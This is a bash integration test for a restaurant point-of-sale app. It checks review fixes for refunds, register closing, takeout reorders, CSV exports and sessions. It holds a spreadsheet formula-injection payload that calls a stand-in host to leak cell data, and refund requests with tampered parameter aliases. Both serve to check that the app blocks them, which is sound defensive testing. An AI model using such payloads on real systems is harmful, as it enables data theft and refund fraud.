#!/bin/bash
# App review fixes (workbook: docs/workbooks/WORKBOOK_APP_REVIEW_FIXES.md).
# H1 aliased return keys, H2 refund payment bound to the bill,
# M3 money audits in the transaction, H3 no counter payment
# after the Z-close, M2 takeout reorder needs pickup + phone,
# M5 spreadsheet-safe CSV exports, M9 live option deltas,
# L13 no session row for a form-less page.
# The refund and closing cases run on a fixture branch, so the
# Z-close never closes branch 1's day.
BASE=http://127.0.0.1:3200
. "$(dirname "$0")/lib.sh"

RUN=$(date +%Y%m%d-%H%M%S)
JA=/tmp/t1_ar_admin.txt
JM=/tmp/t1_ar_manager.txt

spost() { # jar url referrer-page [data args...] -> code; body in /tmp/t1_ar_resp.html
  local jar=$1 url=$2 ref=$3; shift 3
  curl -s -b "$jar" -c "$jar" "$BASE$ref" -o /tmp/t1_ar_spage.html
  local C=$(csrf /tmp/t1_ar_spage.html)
  local T=$(grep -o 'name="form_ticket" value="[^"]*"' /tmp/t1_ar_spage.html | head -1 | sed 's/.*value="//;s/"$//')
  local ARGS=("$@")
  [ -n "$T" ] && ARGS+=(--data-urlencode "form_ticket=$T")
  curl -s -b "$jar" -c "$jar" -o /tmp/t1_ar_resp.html -D /tmp/t1_ar_hdr.txt -w '%{http_code}' -X POST "$BASE$url" \
    -H "Referer: $BASE$ref" "${ARGS[@]}" --data-urlencode "$CTF=$C" $(order_confirm "$url" /tmp/t1_ar_spage.html)
}
switch_branch() { spost "$1" "/admin/branch" "/admin" --data-urlencode "branch_id=$2" >/dev/null; }
location() { grep -i '^location:' /tmp/t1_ar_hdr.txt | tr -d '\r' | sed 's/^[Ll]ocation: *//'; }
table_session() { db1 "SELECT id FROM table_sessions WHERE table_id = $1 ORDER BY id DESC LIMIT 1"; }
ce_add() { # table_id item qty
  curl -s -b $JM "$BASE/admin/counter-entry?mode=dine_in&table_id=$1" -o /dev/null
  spost $JM "/admin/counter-entry/item/$2/add" "/admin/counter-entry/item/$2?mode=dine_in&table_id=$1" \
    --data-urlencode "mode=dine_in" --data-urlencode "table_id=$1" --data-urlencode "quantity=$3" >/dev/null
}
ce_place() { # table_id -> order id
  spost $JM "/admin/counter-entry/place" "/admin/counter-entry?mode=dine_in&table_id=$1" \
    --data-urlencode "mode=dine_in" --data-urlencode "table_id=$1" >/dev/null
  db1 "SELECT id FROM orders WHERE table_session_id = $(table_session $1) ORDER BY id DESC LIMIT 1"
}
nrefunds() { db1 "SELECT count(*) FROM refunds WHERE branch_id = $BID"; }

admin_login $JA
ADMIN_EMAIL=$(read_env STAFF_EMAIL)
ADMIN_LANG=$(db1 "SELECT lang FROM staff WHERE email = '$ADMIN_EMAIL'")
finish() { [ -n "$ADMIN_LANG" ] && db "UPDATE staff SET lang = '$ADMIN_LANG' WHERE email = '$ADMIN_EMAIL'" >/dev/null; }
trap finish EXIT

echo "== setup: fixture branch, items, tables, register_admin manager"
spost $JA "/admin/branches" "/admin/branches/new" \
  --data-urlencode "name=AR Branch $RUN" --data-urlencode "name_en=AR Branch $RUN" \
  --data-urlencode "address=1-1 AR" --data-urlencode "phone=03-0000-0000" \
  --data-urlencode "display_order=9" >/dev/null
BID=$(db1 "SELECT id FROM branches WHERE name = 'AR Branch $RUN'")
switch_branch $JA $BID
CAT=$(create_category $JA "AR Cat $RUN" "AR Cat $RUN")
IA=$(create_item $JA "$CAT" "AR Alpha $RUN" "AR Alpha EN $RUN" 1000 8 kitchen)
IB=$(create_item $JA "$CAT" "AR Beta $RUN" "AR Beta EN $RUN" 1000 8 kitchen)
for t in 1 2 3; do create_table $JA "AR-$t-$RUN" >/dev/null; done
T1=$(db1 "SELECT id FROM dining_tables WHERE label = 'AR-1-$RUN'")
T2=$(db1 "SELECT id FROM dining_tables WHERE label = 'AR-2-$RUN'")
T3=$(db1 "SELECT id FROM dining_tables WHERE label = 'AR-3-$RUN'")
MID=$(make_register_admin $JA $JM "ar-$RUN" "$BID")
[ -n "$BID" ] && [ -n "$IA" ] && [ -n "$IB" ] && [ -n "$T3" ] && [ -n "$MID" ] \
  && ok "setup branch $BID, items $IA/$IB, tables, manager $MID" || ng "setup ($BID $IA $IB $T3 $MID)"

echo "== bills: table 1 (Alpha + Beta, one ¥2,000 cash payment), table 2 (Alpha, ¥1,000)"
ce_add $T1 $IA 1; ce_add $T1 $IB 1; O1=$(ce_place $T1); S1=$(table_session $T1)
spost $JM "/admin/billing/$S1/start" "/admin/billing/$S1" >/dev/null
spost $JM "/admin/billing/$S1/pay" "/admin/billing/$S1" --data-urlencode "method=cash" --data-urlencode "tendered_yen=2000" >/dev/null
P1=$(db1 "SELECT id FROM payments WHERE table_session_id = $S1 AND status = 'captured'")
LA=$(db1 "SELECT id FROM order_items WHERE order_id = $O1 AND item_id = $IA")
ce_add $T2 $IA 1; O2=$(ce_place $T2); S2=$(table_session $T2)
spost $JM "/admin/billing/$S2/start" "/admin/billing/$S2" >/dev/null
spost $JM "/admin/billing/$S2/pay" "/admin/billing/$S2" --data-urlencode "method=card_external" >/dev/null
P2=$(db1 "SELECT id FROM payments WHERE table_session_id = $S2 AND status = 'captured'")
L2=$(db1 "SELECT id FROM order_items WHERE order_id = $O2")
[ "$(db1 "SELECT amount_yen FROM payments WHERE id = $P1")" = "2000" ] && [ -n "$P2" ] \
  && ok "bills paid: session $S1 ¥2,000 cash (payment $P1), session $S2 ¥1,000 card (payment $P2)" \
  || ng "bills ($P1 $P2)"

echo "== AR-H1a: aliased return keys merge per line"
R0=$(nrefunds)
spost $JM "/admin/billing/$S1/refund" "/admin/billing/$S1" --data-urlencode "payment_id=$P1" \
  --data-urlencode "reason=AR alias $RUN" --data-urlencode "qty_$LA=1" --data-urlencode "qty_0$LA=1" >/dev/null
[ "$(nrefunds)" = "$R0" ] && ok "AR-H1a qty_$LA + qty_0$LA (2 units of a 1-unit line) is refused; no refunds row" \
  || ng "AR-H1a aliased keys refunded ($(db1 "SELECT string_agg(amount_yen::text, ',') FROM refunds WHERE payment_id = $P1"))"
spost $JM "/admin/billing/$S1/refund" "/admin/billing/$S1" --data-urlencode "payment_id=$P1" \
  --data-urlencode "reason=AR plus $RUN" --data "qty_%2B$LA=1" --data-urlencode "qty_$LA=1" >/dev/null
[ "$(nrefunds)" = "$R0" ] && ok "AR-H1a qty_+$LA + qty_$LA is refused; no refunds row" || ng "AR-H1a plus alias refunded"
spost $JM "/admin/billing/$S1/refund" "/admin/billing/$S1" --data-urlencode "payment_id=$P1" \
  --data-urlencode "reason=AR return $RUN" --data-urlencode "qty_$LA=1" >/dev/null
spost $JM "/admin/billing/$S1/refund" "/admin/billing/$S1" --data-urlencode "payment_id=$P1" \
  --data-urlencode "reason=AR again $RUN" --data-urlencode "qty_0$LA=1" >/dev/null
RS=$(db1 "SELECT COALESCE(string_agg(amount_yen::text, ',' ORDER BY id), '') FROM refunds WHERE payment_id = $P1")
[ "$RS" = "1000" ] && ok "AR-H1a one honest return refunds ¥1,000; a second return of the same line (as qty_0$LA) is refused" \
  || ng "AR-H1a refunds on payment $P1: $RS"

echo "== AR-H2a / AR-M3: the payment must be the URL's bill's; the return audits in its transaction"
CODE=$(spost $JM "/admin/billing/$S1/refund" "/admin/billing/$S1" --data-urlencode "payment_id=$P2" \
  --data-urlencode "reason=AR cross $RUN" --data-urlencode "qty_$L2=1")
[ "$CODE" = "404" ] && [ "$(db1 "SELECT count(*) FROM refunds WHERE payment_id = $P2")" = "0" ] \
  && ok "AR-H2a session $S1's URL with session $S2's payment answers 404; no refunds row" \
  || ng "AR-H2a cross-bill refund (code $CODE, refunds $(db1 "SELECT count(*) FROM refunds WHERE payment_id = $P2"))"
RID=$(db1 "SELECT id FROM refunds WHERE payment_id = $P1 ORDER BY id DESC LIMIT 1")
AUD=$(db1 "SELECT count(*) FROM staff_audit_logs WHERE action = 'refund.return' AND target_type = 'table_session' AND target_id = $S1 AND detail = 'refund #$RID: AR return $RUN'")
PAUD=$(db1 "SELECT count(*) FROM staff_audit_logs WHERE action = 'billing.counter_payment' AND target_id = $S1 AND staff_id = $MID")
[ "$AUD" = "1" ] && [ "$PAUD" = "1" ] && ok "AR-M3 the return and the counter payment each left exactly one audit row" \
  || ng "AR-M3 audit rows (return $AUD, payment $PAUD)"

echo "== AR-H3a: after the Z-close a bill left open is not paid into the closed day"
ce_add $T3 $IB 1; ce_place $T3 >/dev/null; S3=$(table_session $T3)
spost $JM "/admin/billing/$S3/start" "/admin/billing/$S3" >/dev/null
DAY=$(db1 "SELECT $(printf "((now() AT TIME ZONE 'Asia/Tokyo') - COALESCE((SELECT business_day_start FROM shop_profile WHERE branch_id = %s), '00:00'::time)::interval)::date" "$BID")")
spost $JM "/admin/register/closing/close" "/admin/register/closing" \
  --data-urlencode "business_date=$DAY" --data-urlencode "counted_total=1000" \
  --data-urlencode "open_bills_checked=1" --data-urlencode "carry_forward=1" >/dev/null
Z=$(db1 "SELECT id FROM register_closings WHERE branch_id = $BID AND kind = 'close' AND business_date = '$DAY'")
CF=$(db1 "SELECT count(*) FROM cash_movements WHERE branch_id = $BID AND kind = 'float' AND business_date = '$DAY'::date + 1 AND reason IS NULL")
ZA=$(db1 "SELECT count(*) FROM staff_audit_logs WHERE action = 'register.close' AND target_id = ${Z:-0}")
[ -n "$Z" ] && [ "$CF" = "1" ] && [ "$ZA" = "1" ] \
  && ok "AR-H3b the close $Z, its carry-forward float (stored without text) and its audit row landed together" \
  || ng "AR-H3b close ($Z, carry-forward $CF, audit $ZA)"
spost $JM "/admin/billing/$S3/pay" "/admin/billing/$S3" --data-urlencode "method=card_external" >/dev/null
[ "$(db1 "SELECT count(*) FROM payments WHERE table_session_id = $S3")" = "0" ] \
  && [ "$(db1 "SELECT status FROM table_sessions WHERE id = $S3")" = "bill_requested" ] \
  && ok "AR-H3a the open bill's payment is refused after the close; the bill stays open" \
  || ng "AR-H3a payment after the close ($(db1 "SELECT string_agg(method || ':' || amount_yen, ',') FROM payments WHERE table_session_id = $S3"))"
CODE=$(spost $JM "/admin/register/closing/close" "/admin/register/closing" \
  --data-urlencode "business_date=$DAY" --data-urlencode "counted_total=1000" --data-urlencode "open_bills_checked=1")
[ "$(db1 "SELECT count(*) FROM register_closings WHERE branch_id = $BID AND kind = 'close' AND business_date = '$DAY'")" = "1" ] \
  && [ "$CODE" != "500" ] && ok "AR-H3d a second close is refused (HTTP $CODE), still one close row" \
  || ng "AR-H3d second close (code $CODE)"
curl -s -b $JM "$BASE/admin/register/cash" | tr -d '\n' > /tmp/t1_ar_cash.html
suite_branch_use $JA
# The suite branch starts empty: its own category and item for the
# sections below (reorder, exports, option deltas).
SCAT=$(create_category $JA "AR Suite Cat $RUN" "AR Suite Cat $RUN")
SITEM=$(create_item $JA "$SCAT" "AR Suite Item $RUN" "AR Suite Item EN $RUN" 600 8 kitchen)

echo "== AR-M2: takeout reorder needs the pickup number and the phone"
GJ=/tmp/t1_ar_guest.txt; takeout_enter $GJ
TI=$SITEM
TOID=$(db1 "INSERT INTO orders (branch_id, kind, status, total_yen, customer_name, customer_phone, pickup_number, payment_method)
  VALUES ($SUITE_BID, 'takeout', 'picked_up', 0, 'AR Reorder $RUN', '09099990000', 'AR$RANDOM', 'pickup') RETURNING id" | head -1)
db "INSERT INTO order_items (order_id, item_id, name, unit_price_yen, quantity, line_total_yen, tax_rate)
  SELECT $TOID, id, name, price_yen, 1, price_yen, 8 FROM menu_items WHERE id = $TI" >/dev/null 2>&1
PICK=$(db1 "SELECT pickup_number FROM orders WHERE id = $TOID")
spost $GJ "/takeout/reorder/$TOID" "/takeout/status" --data-urlencode "phone=09099990000" >/dev/null
L1=$(location)
spost $GJ "/takeout/reorder/$TOID" "/takeout/status" --data-urlencode "pickup=$PICK" --data-urlencode "phone=09099990000" >/dev/null
L2=$(location)
[ -n "$TOID" ] && [ "$L1" = "/takeout/status" ] && [ "$L2" = "/takeout/cart" ] \
  && ok "AR-M2 phone alone is sent back to the status lookup; pickup $PICK + phone reaches the cart" \
  || ng "AR-M2 reorder (order $TOID: phone-only -> '$L1', pair -> '$L2')"
# The order was written straight to the table on a showcase item,
# so the fixture cleanup would not see it: it goes now.
[ -n "$TOID" ] && db "DELETE FROM order_items WHERE order_id = $TOID; DELETE FROM orders WHERE id = $TOID" >/dev/null

echo "== AR-M5: exports never start a cell with a formula"
db "INSERT INTO staff_audit_logs (action, target_type, detail) VALUES ('staff.login_failed', 'staff', '=HYPERLINK(\"http://x/?\"&A1) $RUN')" >/dev/null
curl -s -b $JA "$BASE/admin/audit/export?q=login_failed" -o /tmp/t1_ar_audit.csv
grep -q "'=HYPERLINK" /tmp/t1_ar_audit.csv && ! grep -q ",=HYPERLINK" /tmp/t1_ar_audit.csv \
  && ok "AR-M5 the audit CSV writes the typed formula as text ('=HYPERLINK…)" || ng "AR-M5 audit CSV ($(grep -c HYPERLINK /tmp/t1_ar_audit.csv) rows)"
FI=$(create_item $JA "$SCAT" "=AR Formula $RUN" "@AR Formula EN $RUN" 500 8 kitchen)
curl -s -b $JA "$BASE/admin/items/export" -o /tmp/t1_ar_items.csv
grep -q "'=AR Formula $RUN" /tmp/t1_ar_items.csv && grep -q "'@AR Formula EN $RUN" /tmp/t1_ar_items.csv \
  && ok "AR-M5 the items CSV guards a name and an English name that start a formula" || ng "AR-M5 items CSV (item $FI)"
[ -n "$FI" ] && db "UPDATE menu_items SET is_active = false WHERE id = $FI" >/dev/null

echo "== AR-M9: an option's price delta is read live in the cart"
GID=$(db1 "INSERT INTO option_groups (name) VALUES ('AR Opt $RUN') RETURNING id" | head -1)
VID=$(db1 "INSERT INTO option_values (group_id, name, price_delta_yen) VALUES ($GID, 'AR Extra', 100) RETURNING id" | head -1)
# Its own item of the suite branch, so no other case's item gains the option.
MI=$(create_item $JA "$SCAT" "AR Opt Item $RUN" "AR Opt Item EN $RUN" 700 8 kitchen)
db "INSERT INTO item_option_attachments (item_id, group_id, is_required) VALUES ($MI, $GID, false)" >/dev/null
TOK=$(create_table $JA "AR-M9-$RUN"); CJ=/tmp/t1_ar_cust.txt; rm -f $CJ
curl -s -c $CJ -b $CJ $BASE/t/$TOK -o /dev/null
spost $CJ "/item/$MI/add" "/item/$MI" --data-urlencode "quantity=1" --data-urlencode "opt_$GID=$VID" >/dev/null
db "UPDATE option_values SET price_delta_yen = 250 WHERE id = $VID" >/dev/null
spost $CJ /order /cart >/dev/null
MSID=$(db1 "SELECT id FROM table_sessions WHERE table_id = (SELECT id FROM dining_tables WHERE label = 'AR-M9-$RUN') ORDER BY id DESC LIMIT 1")
DELTA=$(db1 "SELECT oio.price_delta_yen FROM order_item_options oio JOIN order_items oi ON oi.id = oio.order_item_id JOIN orders o ON o.id = oi.order_id WHERE o.table_session_id = $MSID ORDER BY oio.id DESC LIMIT 1")
[ "$DELTA" = "250" ] && ok "AR-M9 the delta changed to ¥250 while in the cart; the placed line carries ¥250 (AR-2)" \
  || ng "AR-M9 placed delta '$DELTA' (group $GID value $VID item $MI)"
db "DELETE FROM item_option_attachments WHERE group_id = $GID" >/dev/null
db "UPDATE option_values SET is_active = false WHERE id = $VID" >/dev/null

echo "== AR-L13: a form-less customer page creates no session row"
N0=$(db1 "SELECT count(*) FROM tower_sessions.session")
for _ in 1 2 3; do curl -s -o /dev/null "$BASE/healthz"; curl -s -o /dev/null "$BASE/assets/css/style.css"; done
curl -s -o /dev/null "$BASE/takeout/status"
N1=$(db1 "SELECT count(*) FROM tower_sessions.session")
[ "$((N1 - N0))" -le 1 ] && ok "AR-L13 anonymous reads add at most the one session the status form needs ($N0 -> $N1)" \
  || ng "AR-L13 anonymous reads created $((N1 - N0)) session rows"

result
